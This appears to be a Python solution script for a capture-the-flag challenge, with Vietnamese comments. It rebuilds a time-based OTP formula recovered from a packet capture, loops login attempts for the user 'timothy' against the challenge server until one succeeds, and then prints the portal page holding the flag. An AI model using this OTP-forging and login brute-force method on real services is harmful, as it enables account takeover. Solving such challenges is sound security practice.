import requests
import time
from datetime import datetime

# Danh sách số nhân (mult) chuẩn từ PCAP
S = [1, 3, 5, 7, 9, 11, 15, 17, 19, 21, 23, 25]

def get_otp(username, second):
    alphabet = "abcdefghijklmnopqrstuvwxyz"
    # Công thức rút ra từ PCAP: add = (sec - 38) % 60
    # mult lấy theo chỉ số: (sec - 48) % 12
    add = (second - 38) % 60
    mult = S[(second - 48) % 12]
    
    otp = ""
    for char in username.lower():
        if char in alphabet:
            idx = alphabet.index(char)
            otp += alphabet[(idx * mult + add) % 26]
    return otp

# Sử dụng Session để lưu Cookie đăng nhập
session = requests.Session()
BASE_URL = "http://challenge.utctf.live:9382"
USERNAME = "timothy"

print(f"[*] Đang thực hiện tấn công Timothy... Hãy kiên nhẫn một chút.")
print("[*] Khi thấy thông báo SUCCESS, Flag sẽ hiện ra ngay lập tức.")

try:
    while True:
        # Lấy giây hiện tại của hệ thống
        now = datetime.utcnow()
        current_sec = now.second
        
        # Thử cho giây hiện tại và giây tiếp theo để bù trừ độ trễ mạng
        for offset in [0, 1]:
            target_sec = (current_sec + offset) % 60
            otp = get_otp(USERNAME, target_sec)
            
            try:
                # Gửi request login
                resp = session.post(f"{BASE_URL}/auth", 
                                   json={"username": USERNAME, "otp": otp}, 
                                   timeout=1)
                
                if resp.status_code == 200:
                    print(f"\n\n[!!!] LOGIN THÀNH CÔNG TẠI GIÂY :{target_sec}!")
                    print("[*] Đang dùng Session đã lưu để lấy Flag...")
                    
                    # Truy cập portal để lấy Flag
                    portal_resp = session.get(f"{BASE_URL}/portal")
                    
                    print("\n" + "="*60)
                    print(" NỘI DUNG TRANG PORTAL (TÌM FLAG Ở ĐÂY):")
                    print("="*60)
                    print(portal_resp.text)
                    print("="*60)
                    exit() # Kết thúc khi đã có Flag
                
                # In trạng thái để bạn biết script vẫn đang chạy
                print(f"[{datetime.now().strftime('%H:%M:%S')}] Giây :{target_sec} | OTP: {otp} -> 401", end="\r")
                
            except requests.exceptions.RequestException:
                pass
        
        # Nghỉ một chút để tránh spam quá nhanh
        time.sleep(0.4)

except KeyboardInterrupt:
    print("\n[!] Đã dừng script.")